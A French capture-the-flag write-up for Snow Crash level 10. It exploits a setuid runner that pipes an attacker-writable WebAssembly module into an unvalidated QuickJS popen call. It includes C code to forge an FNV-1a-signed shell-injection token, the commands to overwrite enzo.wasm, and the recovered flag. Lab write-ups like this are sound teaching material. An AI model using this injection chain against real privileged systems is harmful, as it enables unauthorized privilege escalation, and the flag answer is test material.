**Snow Crash — level10**

Arrivé sur le niveau 10.

## Foothold

```sh
level10@snowcrash:~$ id
uid=1011(level10) gid=100(users) groups=100(users),1001(levelgroup),1013(level10)
```

```sh
level10@snowcrash:~$ find / -user flag10 2>/dev/null
/tmp/.flag10#84
/tmp/.flag10
/home/flag10
/opt/snowcrash/level10/enzo.wasm
/opt/snowcrash/level10/enzo_runner
/opt/snowcrash/level10/pipeline.sh
/opt/snowcrash/level10/validate.js
```

Rupture de thème avec 08/09 : ni binaire natif à reverser, ni démon à qui parler, mais une **chaîne d'outils** (un runner natif, un module WebAssembly, un validateur JS) qui tourne en `flag10`.

```sh
level10@snowcrash:/opt/snowcrash/level10$ ls -la
-r-sr-x---  1 flag10 level10  16528  enzo_runner
-rw-rw----  1 flag10 level10 112410  enzo.wasm
-rwxr-x---  1 flag10 level10     95  pipeline.sh
-rw-r-----  1 flag10 level10   3067  validate.js
```

Les droits, lus comme une matrice d'accès :

```sh
-r-sr-x---  flag10 level10   enzo_runner    # r-x groupe + SETUID flag10 → je lis/exécute, il tourne en flag10
-rw-rw----  flag10 level10   enzo.wasm      # rw  groupe            → le SEUL objet que je peux écrire
-rwxr-x---  flag10 level10   pipeline.sh    # r-x groupe            → je lis et j'exécute
-rw-r-----  flag10 level10   validate.js    # r-- groupe            → je LIS seulement
```

Sur les quatre fichiers, trois sont en lecture/exécution, mais **`enzo.wasm` est le seul en écriture**. Couplé au `enzo_runner` **setuid flag10**, l'équation est posée : je contrôle une entrée que consomme un process privilégié.

## pipeline.sh — la documentation du runner

```sh
level10@snowcrash:/opt/snowcrash/level10$ cat pipeline.sh
#!/bin/bash
wasmtime /opt/snowcrash/level10/enzo.wasm | qjs /opt/snowcrash/level10/validate.js
```

95 octets : l'orchestration pure. La sortie standard de `wasmtime enzo.wasm` alimente l'entrée standard de `qjs validate.js`. **Piège à éviter :** lancer ce script directement l'exécute en *level10* → le `popen` final tournerait avec *mes* droits, et le flag resterait illisible. Le privilège ne vient que du setuid de `enzo_runner`, pas du script.

## enzo_runner — la topologie réelle (décompilé)

```c
__ruid = geteuid();                      // euid = flag10 (setuid)
setresgid(getegid(), ...);
setresuid(__ruid, __ruid, __ruid);       // real = eff = saved = flag10  → privilège VERROUILLÉ
setenv("HOME", "/home/flag10", 1);
pipe(fd);                                // fd[0] = lecture, fd[1] = écriture
if (fork() == 0) {                       // fils
    dup2(fd[1], 1);                      // stdout → pipe
    execl("/usr/local/bin/wasmtime", "wasmtime", ".../enzo.wasm", 0);
}                                        // parent
dup2(fd[0], 0);                          // stdin ← pipe
execl("/usr/bin/qjs", "qjs", ".../validate.js", 0);
```

Deux faits décisifs :

1. **`setresuid(euid,euid,euid)`** écrase les trois uid avec flag10 : pas un drop, une **solidification**. Tout le sous-arbre (`wasmtime` *et* `qjs`) tourne en flag10.
2. La topologie : `wasmtime(enzo.wasm).stdout  →  qjs(validate.js).stdin`.

Je contrôle `enzo.wasm` → je contrôle le **programme** qui produit le flux → je contrôle entièrement le **stdin de validate.js**.

Mais les deux exécuteurs ne sont pas symétriques :

- **`wasmtime enzo.wasm`** est lancé **sans `--dir` ni preopen** → sandbox WASI **sans accès disque**. Le wasm ne peut *que* écrire sur stdout. Impressionnant mais menotté : une simple source d'octets.
- **`qjs validate.js`** (QuickJS) n'est **pas** sandboxé, tourne en flag10, accès FS complet, et expose `std`/`os` (fichiers, `popen`). C'est là que vit tout le pouvoir.

## validate.js — décor contre mécanisme

Le script lit une ligne et la passe dans un pipeline de validation d'allure sérieuse. L'essentiel est du **décor**.

Décor pur (défini, **jamais exécuté**) :

- **`_legacy`** : une table CRC32 complète (`0xedb88320`) construite puis jamais appelée.
- **`_xor`** : chiffrement XOR en style point-free — mort.
- **`_schema.validators` (`min/max/charset`)** : le faux sérieux, j'y reviens — c'est *la* pièce manquante.
- **Toute la machinerie FP** (`_c _f _p _b`, monade `Ok/Err`, `tryCatch`) : purement cosmétique.

Décor **actif** (un leurre qui oriente vers la mauvaise faille) :

```js
const _checkReserved = xs => _schema.reserved.includes(xs[1])
    ? Err('reserved identifier') : Ok(xs)   // ['__proto__','constructor','prototype']
```

Une fausse piste **prototype pollution** : on me fait croire que le bug est là.

Ce qui tourne vraiment, une fois le token `v1:<champ>:<sig>` découpé par `split(':')` (longueur 3, version `v1`) :

```js
const _verify = xs => {
    const expected = (_hash(xs[1]) >>> 0).toString(16).padStart(8,'0')
    return xs[2] === expected ? Ok(xs) : Err('signature mismatch')
}
```

`_hash` est **FNV-1a** — public, non cryptographique. `xs[2]` n'est donc pas une signature : c'est une valeur que *je* calcule moi-même à partir de `xs[1]`. Contrainte de cohérence triviale, zéro authentification.

Puis le dispatch :

```js
const _dispatch = {
    [_k0]: x => std.popen('logger -t appd '  + x, 'r'),
    [_k1]: x => std.popen('systemctl reload '+ x, 'r'),
    [_k2]: x => std.popen('ping -c1 '        + x, 'r'),
}
// _k0/_k1/_k2 = _hash('1fc'|'1d0'|'1a4') → routage sur le top byte du hash
```

## La faille

Le schéma déclare pourtant un garde-fou :

```js
validators: { v1: { min:32, max:64, charset:/^[a-f0-9:]+$/ }, ... }
```

Ce charset — le **seul** contrôle qui aurait filtré `;`, espaces, `/`, `>` — n'est **jamais appliqué**. `_schema.validators` n'est référencé nulle part dans le pipeline. `xs[1]` arrive donc **brut** dans `std.popen('logger -t appd ' + xs[1], 'r')`, c.-à-d. `/bin/sh -c "..."`, exécuté par **qjs en flag10**.

Injection de commande shell dans un validateur privilégié qui ne valide pas ce qu'il prétend valider.

## L'exploit

### 1. Générer le token

Le champ `xs[1]` porte la charge ; `xs[2]` doit être son FNV-1a ; le top byte du hash doit tomber sur `fc`/`d0`/`a4` pour toucher un handler. Je brute un `#<nonce>` : tout ce qui suit `#` est un **commentaire shell** (n'altère pas la commande) mais déplace le hash. L'espace avant `#` sépare la cible de redirection du commentaire.

```c
#include <stdint.h>
#include <stdio.h>

uint32_t fnv1a(const char *s) {
    uint32_t h = 0x811c9dc5u;
    while (*s) { h ^= (unsigned char)*s++; h *= 0x01000193u; }
    return h;
}

void find_nonce(const char *base) {          // base se termine par l'espace
    char B[512]; uint32_t h; uint8_t top;
    for (unsigned long n = 0; ; n++) {
        snprintf(B, sizeof(B), "%s#%lu", base, n);
        top = (h = fnv1a(B)) >> 24;
        if (top==0xfc || top==0xd0 || top==0xa4) {
            printf("token : v1:%s:%08x\n", B, h);
            return;
        }
    }
}

int main(void) {
    char *payload = "; cat /home/flag10/.flag > /tmp/.flag10 #78";
    printf("v1:%s:%08x", payload, fnv1a(payload));
}
```

Le nonce `78` (avec l'espace) donne `fc0cd6f7` → top byte `fc` → handler `logger -t appd`. Token final :

```
v1:; cat /home/flag10/.flag > /tmp/.flag10 #78:fc0cd6f7
```

### 2. Le faire émettre par enzo.wasm

La sandbox WASI interdit le disque mais **autorise stdout** — c'est tout ce qu'il faut. Le `main` de `payload.c` imprime le token sur stdout ; je le compile en WASI **hors de la VM** (clang + wasi-sysroot n'y sont pas), puis je le pousse par-dessus `enzo.wasm` via ssh — le droit `rw` groupe autorise l'écrasement.

```sh
$ clang --target=wasm32-wasip1 --sysroot=/usr/share/wasi-sysroot -O2 -o enzo.wasm payload.c
$ ssh -p 4242 level10@localhost 'cat > /opt/snowcrash/level10/enzo.wasm' < enzo.wasm
```

### 3. Déclencher via le setuid

```sh
level10@snowcrash:/opt/snowcrash/level10$ ./enzo_runner
level10@snowcrash:/opt/snowcrash/level10$ ls -la /tmp/.flag10
-rw-r--r-- 1 flag10 users 26 Dec 10 15:36 /tmp/.flag10
level10@snowcrash:/opt/snowcrash/level10$ cat /tmp/.flag10
g457ws0du8osi4t4tlea00cxe
```

`enzo_runner` est **silencieux en cas de succès** (validate.js n'imprime que sur erreur, via `std.err.puts`) : la preuve, c'est le fichier qui apparaît en `flag10:users`, monde-lisible.

## La chaîne complète

```
j'écris enzo.wasm  (-rw-rw---- groupe level10)
  └─ ./enzo_runner  (-r-sr-x--- SETUID flag10, setresuid verrouille uid=flag10)
       └─ wasmtime enzo.wasm | qjs validate.js        (les deux en flag10)
            ├─ wasmtime : sandbox WASI sans --dir → ne peut QUE écrire sur stdout
            │    └─ émet  v1:; cat /home/flag10/.flag > /tmp/.flag10 #78 :fc0cd6f7
            └─ qjs validate.js : NON sandboxé, flag10, accès FS complet
                 └─ split→len3→'v1'→not reserved→_verify(FNV)→dispatch[fc]
                      └─ std.popen('logger -t appd ' + xs[1])   ← xs[1] jamais filtré
                           └─ /bin/sh : logger… ; cat /home/flag10/.flag > /tmp/.flag10
                                └─ écrit en flag10, umask 022 → world-readable
                                     └─ je lis /tmp/.flag10 en level10
```

## Exfiltration

Écho des niveaux 05/06 : la commande s'exécute en flag10 mais je n'ai pas de canal de retour direct. Je redirige donc la sortie vers `/tmp/.flag10`, créé par flag10 avec un umask par défaut (`022`) → `-rw-r--r--`, monde-lisible. Je le relis ensuite tranquillement en level10.

La faille : un validateur tournant en flag10 (qjs, non sandboxé) passe à `std.popen` une entrée entièrement contrôlée par l'attaquant sans jamais appliquer le charset qu'il déclare — injection de commande shell. L'inversion pédagogique du niveau : le composant « dangereux » (exécution WebAssembly native) est menotté par la sandbox WASI, tandis que la RCE vit dans le composant « anodin », un simple script de validation.

token level10 :
```sh
g457ws0du8osi4t4tlea00cxe
```